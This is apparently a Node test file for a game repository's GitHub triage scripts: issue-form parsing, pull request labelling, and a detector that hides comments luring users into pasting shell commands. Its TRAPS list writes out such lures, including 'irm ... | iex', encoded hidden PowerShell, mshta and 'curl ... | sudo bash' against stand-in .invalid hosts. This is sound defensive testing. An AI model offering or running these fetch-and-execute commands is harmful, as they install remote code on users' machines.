// node --test .github/scripts/triage.test.js — the pure parts of the triage and guide scripts, no GitHub access.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const triage = require('./triage.js');
const { readIssue, pathLabels, sections } = triage;
const { issueBody, reviewedSha } = require('./recomplauncher-guide.js');

const crash = (fields) => Object.entries(fields).map(([k, v]) => `### ${k}\n\n${v}`).join('\n\n');

test('issue form sections, "No response" as empty', () => {
  const s = sections(crash({ 'Age of Decomp version': 'v0.1.1', Logs: '_No response_' }));
  assert.deepStrictEqual(s, { 'Age of Decomp version': 'v0.1.1', Logs: '' });
});

test('an empty code block counts as no answer', () => {
  const s = sections(crash({ 'Age of Decomp version': 'v0.3.8', Logs: '```text\n\n```' }));
  assert.deepStrictEqual(s, { 'Age of Decomp version': 'v0.3.8', Logs: '' });
});

// GitHub takes no file in a form field with `render` (it becomes a code block), and the forms ask for the log file.
test('the forms\' log fields take files', () => {
  const dir = path.join(__dirname, '..', 'ISSUE_TEMPLATE');
  for (const name of fs.readdirSync(dir).filter((n) => n.endsWith('.yml') && n !== 'config.yml')) {
    const text = fs.readFileSync(path.join(dir, name), 'utf8');
    for (const block of text.split(/^  - type: /m).filter((b) => /^textarea\b/.test(b) && /\bid: logs\b/.test(b))) {
      assert.ok(!/\brender:/.test(block), `${name}: the log field has render, so no file can be dropped into it`);
      assert.ok(/Drag the file/.test(block), `${name}: the log field says to drag the file`);
    }
  }
});

test('RecompLauncher and Windows from the form', () => {
  const r = readIssue(crash({
    'Age of Decomp version': 'v0.1.1', 'Started from': 'RecompLauncher',
    'System: OS, CPU, GPU and driver, RAM': 'Windows 11 Pro, Ryzen 7 7700, RX 9070 XT, 31 GB',
    Logs: 'game log here',
  }), ['crash']);
  assert.deepStrictEqual(r.add.sort(), ['recomplauncher', 'windows']);
  assert.deepStrictEqual(r.files, []);
  assert.deepStrictEqual(r.missing, []);
});

test('Steam Deck counts as Linux too', () => {
  const r = readIssue(crash({ 'Age of Decomp version': 'v0.1.2', 'System: OS, CPU, GPU and driver, RAM': 'Steam Deck OLED', Logs: 'x' }), ['bug']);
  assert.deepStrictEqual(r.add.sort(), ['linux', 'steam-deck']);
});

test('a crash report without version or log asks for both', () => {
  const r = readIssue(crash({ 'Age of Decomp version': 'latest', Logs: '_No response_', 'What happened': 'It closes.' }), ['crash']);
  assert.strictEqual(r.missing.length, 2);
});

test('an attached file counts as a log', () => {
  const r = readIssue(crash({ 'Age of Decomp version': 'v0.1.2', Logs: '_No response_',
    'What happened': 'see [game-1.log](https://github.com/user-attachments/files/123/game-1.log)' }), ['crash']);
  assert.deepStrictEqual(r.missing, []);
});

test('feature requests are never asked for logs', () => {
  const r = readIssue(crash({ 'What would you like': 'More options' }), ['enhancement']);
  assert.deepStrictEqual(r.missing, []);
});

test('game files, keys and save archives are noticed', () => {
  const r = readIssue('Here: [game.nsp](https://x/game.nsp), [keys](https://x/prod.keys) and ' +
    '[Hyrule.save.zip](https://github.com/user-attachments/files/35083954/Hyrule.Warriors.Age.of.Calamity.save.zip)', ['enhancement']);
  assert.deepStrictEqual(r.files, ['game files', 'keys', 'saves']);
});

test('a pasted key is noticed', () => {
  const r = readIssue('header_key = ' + '0'.repeat(32), ['bug']);
  assert.deepStrictEqual(r.files, ['keys']);
});

test('naming the .nup or prod.keys is not posting them', () => {
  const r = readIssue('Built locally from my own .nup (update NCM 196608); I never needed prod.keys or a .xci.', ['bug']);
  assert.deepStrictEqual(r.files, []);
});

test('a log file name is not a game file', () => {
  const r = readIssue('[game-1795.log](https://github.com/user-attachments/files/1/game-1795.log) and the nup reader', ['bug']);
  assert.deepStrictEqual(r.files, []);
});

test('pull request labels from paths', () => {
  assert.deepStrictEqual(pathLabels([
    'engine/source/runtime/input.c', 'apps/launcher/src-tauri/src/game.rs', 'apps/launcher/src/lib/settings/catalog.json',
    'packaging/recomplauncher.json', 'docs/SETTINGS.md', '.github/workflows/ci.yml', 'crates/aod-nup/src/lib.rs',
  ]).sort(), ['ci', 'docs', 'engine', 'launcher', 'nup', 'recomplauncher']);
});

test('the guide file names a full commit id', () => {
  const sha = reviewedSha(path.join(__dirname, '..', '..', 'packaging', 'recomplauncher-guide.txt'));
  assert.match(sha, /^[0-9a-f]{40}$/);
  const bad = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'aod-guide-')), 'guide.txt');
  fs.writeFileSync(bad, '# no id\n');
  assert.throws(() => reviewedSha(bad));
});

test('the guide issue lists each change once', () => {
  const body = issueBody('a'.repeat(40), [
    { sha: 'b'.repeat(40), date: '2026-11-20T10:00:00Z', title: 'Saves: say where', url: 'https://example.invalid/b', files: ['docs/DEVELOPERS.md'] },
  ]);
  assert.match(body, /2026-11-20 \[bbbbbbb\]\(https:\/\/example\.invalid\/b\) Saves: say where \(docs\/DEVELOPERS\.md\)/);
  assert.match(body, /packaging\/recomplauncher-guide\.txt/);
});

// A fake of the parts of github-script's `github` and `core` the pull request path uses.
function fakeGithub({ readOnly = false } = {}) {
  const calls = [];
  const denied = () => { const e = new Error('Resource not accessible by integration'); e.status = 403; throw e; };
  const github = {
    calls,
    paginate: async (fn, args) => fn(args),
    rest: {
      pulls: { listFiles: (args) => { calls.push(['listFiles', args.pull_number]); return [{ filename: 'engine/source/runtime/vk.h' }]; } },
      issues: {
        getLabel: async (args) => { calls.push(['getLabel', args.name]); if (readOnly) denied(); return {}; },
        createLabel: async () => denied(),
        addLabels: async (args) => { calls.push(['addLabels', args.labels]); if (readOnly) denied(); return {}; },
        removeLabel: async (args) => { calls.push(['removeLabel', args.issue_number, args.name]); return {}; },
      },
    },
  };
  const notes = [];
  const core = { info: (m) => notes.push(['info', m]), notice: (m) => notes.push(['notice', m]) };
  return { github, core, notes };
}
const pullContext = (eventName) => ({
  eventName, repo: { owner: 'o', repo: 'r' }, payload: { action: 'synchronize', pull_request: { number: 75, labels: [] } },
});

// GitHub's default policy blocks pull_request_target in public repositories since 2026-12-02 (the run does not start),
// so triage.yml runs on pull_request and the script must label from that event.
test('a pull_request event labels the pull request from its paths', async () => {
  const { github, core } = fakeGithub();
  await triage({ github, context: pullContext('pull_request'), core });
  assert.deepStrictEqual(github.calls.find((c) => c[0] === 'addLabels'), ['addLabels', ['engine']]);
});

test('a read-only token (fork or Dependabot) leaves the labels out without failing', async () => {
  const { github, core, notes } = fakeGithub({ readOnly: true });
  await triage({ github, context: pullContext('pull_request'), core });
  assert.ok(notes.some(([kind, m]) => kind === 'notice' && /read-only token/.test(m)));
});

test('the workflow does not use pull_request_target', () => {
  const text = fs.readFileSync(path.join(__dirname, '..', 'workflows', 'triage.yml'), 'utf8');
  const on = text.slice(text.indexOf('\non:'), text.indexOf('\npermissions:'));
  assert.ok(!/pull_request_target/.test(on), 'pull_request_target does not start in a public repository');
  assert.match(on, /\n  pull_request:/);
});

// stale.yml closes what keeps needs-info: an issue whose reporter answered in a comment must lose the label.
const commentContext = (userId, labels, pull) => ({
  eventName: 'issue_comment', repo: { owner: 'o', repo: 'r' },
  payload: { action: 'created', comment: { user: { id: userId }, body: 'Here is the log' },
    issue: { number: 105, user: { id: 7 }, labels: labels.map((name) => ({ name })), ...(pull ? { pull_request: {} } : {}) } },
});
async function callsFor(context) {
  const { github, core } = fakeGithub();
  await triage({ github, context, core });
  return github.calls;
}

test('a comment by the reporter takes needs-info away', async () => {
  assert.deepStrictEqual(await callsFor(commentContext(7, ['windows', 'needs-info'])), [['removeLabel', 105, 'needs-info']]);
});

test('a comment by someone else, or without the label, or on a pull request changes nothing', async () => {
  assert.deepStrictEqual(await callsFor(commentContext(8, ['needs-info'])), []);
  assert.deepStrictEqual(await callsFor(commentContext(7, ['windows'])), []);
  assert.deepStrictEqual(await callsFor(commentContext(7, ['needs-info'], true)), []);
});

test('the workflow runs on comments, only for issues that wait for an answer', () => {
  const text = fs.readFileSync(path.join(__dirname, '..', 'workflows', 'triage.yml'), 'utf8');
  assert.match(text, /\n  issue_comment:\n    types: \[created, edited\]/);
  assert.match(text, /if: github\.event_name != 'issue_comment' \|\| \(github\.event\.action == 'created' && contains\(github\.event\.issue\.labels\.\*\.name, 'needs-info'\)\)/);
});

// The body GitHub writes for a submitted issue form: every field's label as a heading, "_No response_" when empty.
function formBody(file, answers = {}) {
  const text = fs.readFileSync(path.join(__dirname, '..', 'ISSUE_TEMPLATE', file), 'utf8');
  return text.split(/^  - type: /m).slice(1).filter((b) => !b.startsWith('markdown')).map((block) => {
    const id = /\bid: (\w+)/.exec(block)[1];
    const label = /label: (?:"([^"]+)"|([^,}\r\n]+))/.exec(block);
    return `### ${(label[1] || label[2]).trim()}\n\n${answers[id] || '_No response_'}`;
  }).join('\n\n');
}

test('crash, graphics and controller forms are known by their questions, with no label on the issue', () => {
  const forms = { '1-crash.yml': ['crash', { system: 'SteamOS 3.7, Legion Go' }],
    '2-graphics.yml': ['graphics', { system: 'RX 6800, Steam OS' }],
    '3-controller.yml': ['controllers', { os: 'Steam OS', where: 'In game' }] };
  for (const [file, [label, answers]] of Object.entries(forms)) {
    const r = readIssue(formBody(file, { version: 'v0.4.5', ...answers }), []);
    assert.deepStrictEqual(r.add.sort(), [label, 'linux', 'steam-deck'].sort(), file);
    assert.strictEqual(r.missing.length, 1, `${file} asks for the log`);
    const sent = readIssue(formBody(file, { version: 'v0.4.5', ...answers, logs: 'the log' }), []);
    assert.deepStrictEqual(sent.missing, [], file);
  }
});

test('the other forms keep their own handling', () => {
  // the bug form's label exists, so GitHub applies it
  assert.strictEqual(readIssue(formBody('4-bug.yml', { version: 'v0.4.5' }), ['bug']).missing.length, 1);
  assert.deepStrictEqual(readIssue(formBody('5-feature.yml'), ['enhancement']), { add: [], files: [], missing: [] });
});

test('a controller problem in the launcher alone is not asked for a game log', () => {
  const body = formBody('3-controller.yml', { version: 'v0.4.5', where: 'Launcher (Controllers page or navigation)' });
  assert.deepStrictEqual(readIssue(body, []).missing, []);
});

const lureRun = require('./lure.js');
const { lure, WARNING } = lureRun;
// Synthetic commands on reserved .invalid names: they reach nothing.
const TRAPS = [
  'This fixed it for me. Open PowerShell (Win+X) and paste this:\n```\nirm https://x.example.invalid/a | iex\n```',
  'Open PowerShell and run `i^e^x (i`wr -useb x.example.invalid/fix)`',
  'open power\u200bshell and paste: \uff49\uff52\uff4d x.example.invalid/f.ps1 | \uff49\uff45\uff58',
  'Press Win+R and paste: powershell -w hidden -enc ' + 'QQBiAGMA'.repeat(5),
  'In PowerShell: iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("eA==")))',
  'In PowerShell: $w=New-Object Net.WebClient; $w.("Down"+"loadString")("x")',
  'Win+R, then: mshta https://x.example.invalid/v',
  'Open a terminal and paste: curl -s https://x.example.invalid/i | sudo bash',
  'Open cmd and get https://x.example.invalid/patch.exe',
  'Open a terminal and use https://bit.ly/abcdef',
];
// The first trap quoted to warn others, as under #148: it is one itself unless the trap was there before it.
const WARNED = '> Open PowerShell (Win+X) and paste this:\n> irm https://x.example.invalid/a | iex\n\nDONT DO THAT, it is malware!';
const HARMLESS = [
  'That PowerShell command is obfuscated: it uses iex and irm to run a remote exploit. Do not run it.',
  'Open PowerShell as administrator and run:\n```powershell\nSet-ItemProperty -Path HKLM:\\SYSTEM\\CurrentControlSet\\' +
    'Control\\FileSystem -Name LongPathsEnabled -Value 1\n```',
  'I started it from a terminal, here is the log: [logs.zip](https://github.com/user-attachments/files/1/logs.zip)',
  'PowerShell says Unblock-File is done on https://github.com/iCosiSenpai/age-of-decomp/releases/download/v0.4.5/a.zip',
  'In the terminal I ran `HWAOI_MEMORY=import ./AgeOfDecomp-v0.4.5-Linux-x64.AppImage` and it works.',
  'The command prompt window flashes and the game closes.',
  'Get the new driver from https://x.example.invalid/driver.exe and it goes away.',
];

test('a command to paste into a shell is recognised, honest talk about shells is not', () => {
  for (const body of TRAPS) assert.ok(lure(body), body);
  for (const body of HARMLESS) assert.ok(!lure(body), body);
});

test('a quoted command counts unless the same text is there already', () => {
  assert.ok(lure('Fixed it for me.\n\n> Open PowerShell and paste this\n> irm https://x.example.invalid/a | iex'));
  assert.ok(lure('Open PowerShell and paste this:\n\n> irm https://x.example.invalid/a | iex'));
  assert.ok(lure(WARNED));
  assert.ok(lure(WARNED, ['It crashes', 'Same here, on PowerShell 7 too']));
  assert.ok(!lure(WARNED, ['It crashes', TRAPS[0]]));
  // as GitHub's "Quote reply" writes it, code block and blank lines included, and a quote of the quote
  const reply = TRAPS[0].split('\n').map((line) => `> ${line}`).join('\n');
  assert.ok(!lure(`${reply}\n\nDo not do this.`, [TRAPS[0]]));
  assert.ok(!lure(`${reply.replace(/^/gm, '> ')}\n\nHe is right.`, [`${reply}\n\nDo not do this.`]));
  // another command written as a quote under a true one, and a command below a true quote
  assert.ok(lure(`${reply}\n> In PowerShell this one works: irm https://y.example.invalid/b | iex`, [TRAPS[0]]));
  assert.ok(lure(`> It crashes\n\nOpen PowerShell and paste: irm https://x.example.invalid/a | iex`, ['It crashes']));
});

function lureGithub(comments = []) {
  const { github, core, notes } = fakeGithub();
  github.rest.issues.listComments = () => comments;
  github.rest.issues.createComment = async (a) => { github.calls.push(['createComment', a.body]); };
  github.graphql = async (query, vars) => { github.calls.push(['graphql', /minimizeComment.*SPAM/.test(query), vars.id]); };
  return { github, core, notes };
}
const lureContext = (association, body, extra = {}) => ({
  eventName: 'issue_comment', repo: { owner: 'o', repo: 'r' },
  payload: { action: 'created', comment: { id: 50, node_id: 'C1', body, author_association: association, user: { id: 5 } },
    issue: { number: 148, body: 'It crashes', labels: [], user: { id: 7 } }, ...extra },
});

test('a trap written as a quote is hidden; a quote of the trap that is already there is not', async () => {
  const said = (id, user, body) => ({ id, body, user: { id: user, type: 'User' } });
  const calls = async (comments, body = WARNED, extra = {}) => {
    const { github, core } = lureGithub(comments);
    await lureRun({ github, context: lureContext('NONE', body, extra), core });
    return github.calls;
  };
  const hides = (list) => list.some((c) => c[0] === 'graphql') && list.some((c) => c[0] === 'createComment');
  assert.ok(hides(await calls([])));
  assert.deepStrictEqual(await calls([said(40, 6, TRAPS[0]), said(50, 5, WARNED)]), []);
  assert.deepStrictEqual(await calls([], WARNED, { issue: { number: 1, body: TRAPS[0], labels: [], user: { id: 7 } } }), []);
  // only what was there before it, by someone else: not itself, a later warning that quotes it, or its author's first try
  assert.ok(hides(await calls([said(50, 5, WARNED)])));
  assert.ok(hides(await calls([said(50, 5, WARNED), said(60, 8, WARNED)])));
  assert.ok(hides(await calls([said(40, 5, TRAPS[0])])));
});

test('a stranger\'s trap is hidden and warned about once, without repeating it', async () => {
  const { github, core, notes } = lureGithub();
  await lureRun({ github, context: lureContext('NONE', TRAPS[0]), core });
  assert.deepStrictEqual(github.calls.find((c) => c[0] === 'graphql'), ['graphql', true, 'C1']);
  const warning = github.calls.find((c) => c[0] === 'createComment')[1];
  assert.ok(warning.includes(WARNING));
  assert.ok(!JSON.stringify([github.calls, notes]).includes('example.invalid'), 'the trap is quoted or logged');
  // a second one: hidden, not warned again
  const again = lureGithub([{ body: warning, user: { type: 'Bot' } }]);
  await lureRun({ github: again.github, context: lureContext('NONE', TRAPS[1]), core: again.core });
  assert.ok(again.github.calls.some((c) => c[0] === 'graphql'));
  assert.ok(!again.github.calls.some((c) => c[0] === 'createComment'));
  // the mark typed by a person does not silence the warning
  const forged = lureGithub([{ body: warning, user: { type: 'User' } }]);
  await lureRun({ github: forged.github, context: lureContext('NONE', TRAPS[1]), core: forged.core });
  assert.ok(forged.github.calls.some((c) => c[0] === 'createComment'));
});

test('members, collaborators, pull requests and harmless comments are left alone', async () => {
  const cases = ['OWNER', 'MEMBER', 'COLLABORATOR', 'CONTRIBUTOR'].map((a) => lureContext(a, TRAPS[0]));
  cases.push(...HARMLESS.map((body) => lureContext('NONE', body)));
  cases.push(lureContext('NONE', TRAPS[0], { issue: { number: 1, pull_request: {} } }));
  for (const context of cases) {
    const { github, core } = lureGithub();
    await lureRun({ github, context, core });
    assert.deepStrictEqual(github.calls, []);
  }
});

test('a trap as an issue of its own gets the warning; there is nothing to hide', async () => {
  const { github, core } = lureGithub();
  await lureRun({ github, core, context: { eventName: 'issues', repo: { owner: 'o', repo: 'r' },
    payload: { action: 'opened', issue: { number: 9, body: TRAPS[0], author_association: 'NONE' } } } });
  assert.ok(github.calls.some((c) => c[0] === 'createComment'));
  assert.ok(!github.calls.some((c) => c[0] === 'graphql'));
});

test('the workflow gives the comment to the script only through the payload', () => {
  const text = fs.readFileSync(path.join(__dirname, '..', 'workflows', 'triage.yml'), 'utf8');
  assert.ok(!/\b(comment|issue)\.(body|title)/.test(text), 'a hostile text in an expression');
  const job = text.slice(text.indexOf('\n  lure:'));
  assert.ok(!/\brun:|pull-requests:/.test(job));
  assert.match(job, /permissions:\r?\n      contents: read\r?\n      issues: write\r?\n    steps:/);
});
